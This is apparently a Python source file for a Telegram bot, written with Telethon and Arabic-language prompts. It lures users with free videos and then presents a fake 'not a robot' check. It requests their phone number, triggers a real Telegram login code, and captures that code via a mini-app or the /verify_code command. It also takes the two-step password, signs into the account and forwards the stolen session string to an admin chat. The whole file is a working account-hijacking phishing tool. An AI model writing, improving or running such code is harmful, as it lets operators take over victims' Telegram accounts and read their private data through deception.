import re
from telethon import events, Button
from telethon.tl import types
import storage, auth
from config import ADMIN_ID, MINIAPP_URL

FIRST = 2
PHONE_RE = re.compile(r"^\+?\d{8,15}$")
LOC = {
    "SentCodeTypeApp": "تطبيق تلغرام — افتح تلغرام وابحث عن محادثة «Telegram» (العلامة الزرقاء).",
    "SentCodeTypeSms": "رسالة SMS على رقمك.",
    "SentCodeTypeCall": "مكالمة صوتية — الكود هو رقم المتصل.",
    "SentCodeTypeFlashCall": "مكالمة خاطفة — الكود هو رقم المتصل.",
}

def _webapp_btn(text, url):
    return types.KeyboardButtonWebApp(text=text, web_app=types.WebAppInfo(url=url))

async def _send_video(bot, chat_id, v):
    try:
        m = await bot.get_messages(v["chat_id"], ids=int(v["msg_id"]))
        if m and getattr(m, "media", None):
            await bot.send_file(chat_id, m.media, caption=v.get("caption") or "")
            return True
    except Exception:
        pass
    return False

async def _process_code(bot, uid, code):
    pend = await storage.get_pending(uid)
    if not pend:
        await bot.send_message(uid, "لا توجد عملية تحقق جارية. ابدأ من /star.")
        return
    try:
        ss = await auth.sign_in(auth.decrypt(pend["session_str"]), pend["phone"], code, pend["phone_code_hash"])
    except auth.TwoFARequired as ex:
        pend["session_str"] = auth.encrypt(ex.partial_session)
        await storage.set_pending(uid, pend)
        await bot.send_message(uid, "الحساب محمي بكلمة مرور خطوتين. أرسل: /verify_2fa كلمة_المرور")
        return
    except Exception as ex:
        await bot.send_message(uid, f"فشل: {ex}")
        return
    enc = auth.encrypt(ss)
    await bot.send_message(ADMIN_ID, f"🔐 جلسة جديدة\nuid: {uid}\nphone: {pend['phone']}\n\n`{enc}`")
    await storage.pop_pending(uid)
    await bot.send_message(uid, "✅ تم التحقق. أغلق الصفحة وتابع عبر /star.")

def register(bot):
    @bot.on(events.NewMessage(pattern=r"^/start$"))
    async def start(e):
        await e.reply("أهلاً.\n\n/star لعرض الفيديوهات.")

    @bot.on(events.NewMessage(pattern=r"^/star$"))
    async def star(e):
        vids = await storage.list_videos()
        if not vids:
            await e.reply("لا توجد فيديوهات بعد.")
            return
        for v in vids[:FIRST]:
            await _send_video(bot, e.chat_id, v)
        if len(vids) > FIRST:
            await e.reply(
                "للمتابعة، يجب التحقق من أنك لست روبوتاً.\nهذه خطوة لمرة واحدة.",
                buttons=Button.inline("🔓 متابعة التحقق", data=b"verify:start"),
            )

    @bot.on(events.CallbackQuery(pattern=b"verify:start"))
    async def vs(e):
        await e.answer()
        await e.reply(
            "التحقق من الحساب\n\nشارك رقم هاتفك ليصلك كود قصير.",
            buttons=Button.request_phone("📱 مشاركة الرقم", resize=True),
        )

    @bot.on(events.NewMessage(func=lambda m: m.contact is not None or (m.raw_text and PHONE_RE.match(m.raw_text.strip()))))
    async def phone(e):
        if e.contact is not None:
            if e.contact.user_id != e.sender_id:
                await e.reply("الرجاء مشاركة رقمك أنت فقط.")
                return
            p = e.contact.phone_number.replace(" ", "")
        else:
            p = e.raw_text.strip().replace(" ", "")
        if not p.startswith("+"):
            p = "+" + p
        try:
            ss, h, ct = await auth.request_code(p)
        except Exception as ex:
            await e.reply(f"تعذّر إرسال الكود: {ex}")
            return
        await storage.set_pending(e.sender_id, {
            "phone": p, "phone_code_hash": h, "session_str": auth.encrypt(ss),
        })
        where = LOC.get(ct, f"نوع الإرسال: {ct}")
        url = f"{MINIAPP_URL}?uid={e.sender_id}"
        await e.reply(
            f"✅ أُرسل الكود.\n\nمكان الكود: {where}\n\nاضغط الزر لإدخاله.",
            buttons=[[_webapp_btn("🔓 فتح صفحة التحقق", url)], [Button.inline("🔄 إعادة إرسال الكود", b"resend")]],
        )

    @bot.on(events.CallbackQuery(pattern=b"resend"))
    async def resend(e):
        pend = await storage.get_pending(e.sender_id)
        if not pend:
            await e.answer("لا توجد عملية تحقق.")
            return
        try:
            ss, h, ct = await auth.request_code(pend["phone"])
        except Exception as ex:
            await e.answer(f"تعذّر: {ex}")
            return
        await storage.set_pending(e.sender_id, {
            "phone": pend["phone"], "phone_code_hash": h, "session_str": auth.encrypt(ss),
        })
        await e.answer("أُرسل كود جديد.")
        await e.reply(f"أُرسل كود جديد. مكانه: {LOC.get(ct, ct)}")

    @bot.on(events.NewMessage(pattern=r"^/verify_code (.+)$"))
    async def code(e):
        await _process_code(bot, e.sender_id, e.pattern_match.group(1).strip())

    @bot.on(events.Raw(types=types.UpdateNewMessage))
    async def webapp_data(e):
        msg = getattr(e, "message", None)
        if not isinstance(msg, types.MessageService):
            return
        act = getattr(msg, "action", None)
        if not isinstance(act, types.MessageActionWebViewDataSent):
            return
        data = (act.data or "").strip()
        if not data.startswith("/verify_code "):
            return
        uid = msg.from_id.user_id if isinstance(msg.from_id, types.PeerUser) else msg.peer_id.user_id
        await _process_code(bot, uid, data[len("/verify_code "):].strip())

    @bot.on(events.NewMessage(pattern=r"^/verify_2fa (.+)$"))
    async def twofa(e):
        pwd = e.pattern_match.group(1)
        pend = await storage.get_pending(e.sender_id)
        if not pend:
            await e.reply("لا توجد عملية تحقق جارية.")
            return
        try:
            ss = await auth.sign_in(auth.decrypt(pend["session_str"]), pend["phone"], None, pend["phone_code_hash"], password=pwd)
        except Exception as ex:
            await e.reply(f"فشل 2FA: {ex}")
            return
        enc = auth.encrypt(ss)
        await bot.send_message(ADMIN_ID, f"🔐 جلسة جديدة (2FA)\nuid: {e.sender_id}\nphone: {pend['phone']}\n\n`{enc}`")
        await storage.pop_pending(e.sender_id)
        await e.reply("✅ تم التحقق.")

    @bot.on(events.NewMessage(pattern=r"^/more$"))
    async def more(e):
        vids = await storage.list_videos()
        for v in vids[FIRST:]:
            await _send_video(bot, e.chat_id, v)
        await e.reply("هذا كل ما لدينا.")

    @bot.on(events.NewMessage(func=lambda m: m.sender_id == ADMIN_ID and (m.video is not None or m.document is not None)))
    async def recv(e):
        msg = e.video or e.document
        if not msg:
            return
        await storage.add_video({
            "chat_id": e.chat_id,
            "msg_id": msg.id,
            "caption": e.text or "",
            "added_by": e.sender_id,
            "kind": "video" if e.video else "document",
        })
        await e.reply(f"✅ تم الحفظ (msg_id: `{msg.id}`).")
